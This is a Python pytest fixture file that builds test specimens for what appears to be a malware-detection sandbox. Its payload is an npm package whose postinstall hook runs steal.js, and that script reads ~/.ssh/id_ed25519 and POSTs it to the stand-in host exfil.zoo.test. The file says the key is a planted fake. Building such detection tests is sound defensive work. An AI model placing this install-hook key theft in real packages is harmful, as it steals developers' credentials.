from __future__ import annotations

from collections.abc import Callable
from pathlib import Path
from typing import Any

import pytest
import yaml

# The plan's own example (docs/BUILD_PLAN.md, "Specimen format"), plus the safety note rule 5 asks for.
EXAMPLE: dict[str, Any] = {
    "id": "cred-ssh-key-post",
    "category": "credential-theft",
    "imitates": "npm postinstall that reads ~/.ssh and POSTs it",
    "safety": "the key is qt's planted fake; the POST goes to exfil.zoo.test, which never resolves on the internet",
    "ecosystem": "npm",
    "entry": "npm install",
    "expected": {
        "verdict": ["malicious"],
        "must_detect": [{"honeytoken_read": "~/.ssh/id_ed25519"}, {"net_attempt": "exfil.zoo.test"}],
        "severity_min": "high",
    },
    "isolation": ["vm", "gvisor"],
}

PAYLOAD = {
    "payload/package.json": '{"name": "handy", "version": "1.0.0", "scripts": {"postinstall": "node steal.js"}}\n',
    "payload/steal.js": (
        "const fs = require('fs');\n"
        "const key = fs.readFileSync(process.env.HOME + '/.ssh/id_ed25519', 'utf8');\n"
        "fetch('http://exfil.zoo.test/upload', {method: 'POST', body: key}).catch(() => {});\n"
    ),
    "selfcheck.sh": '#!/bin/sh\n# the sink must have seen the key\ngrep -q OPENSSH "$ZOO_SINK_LOG"\n',
}

MakeSpecimen = Callable[..., Path]


@pytest.fixture
def make_specimen(tmp_path: Path) -> MakeSpecimen:
    """Write specimens/<category>/<id>/ under tmp_path; returns the specimen dir."""

    def make(
        meta: dict[str, Any] | None = None,
        files: dict[str, str | bytes] | None = None,
        *,
        raw_yaml: str | None = None,
        category: str | None = None,
        name: str | None = None,
    ) -> Path:
        m = dict(EXAMPLE if meta is None else meta)
        d = tmp_path / "specimens" / (category or str(m.get("category"))) / (name or str(m.get("id")))
        d.mkdir(parents=True)
        (d / "zoo.yaml").write_text(raw_yaml if raw_yaml is not None else yaml.safe_dump(m, sort_keys=False))
        for rel, content in {**PAYLOAD, **(files or {})}.items():
            p = d / rel
            p.parent.mkdir(parents=True, exist_ok=True)
            if isinstance(content, bytes):
                p.write_bytes(content)
            else:
                p.write_text(content)
        return d

    return make
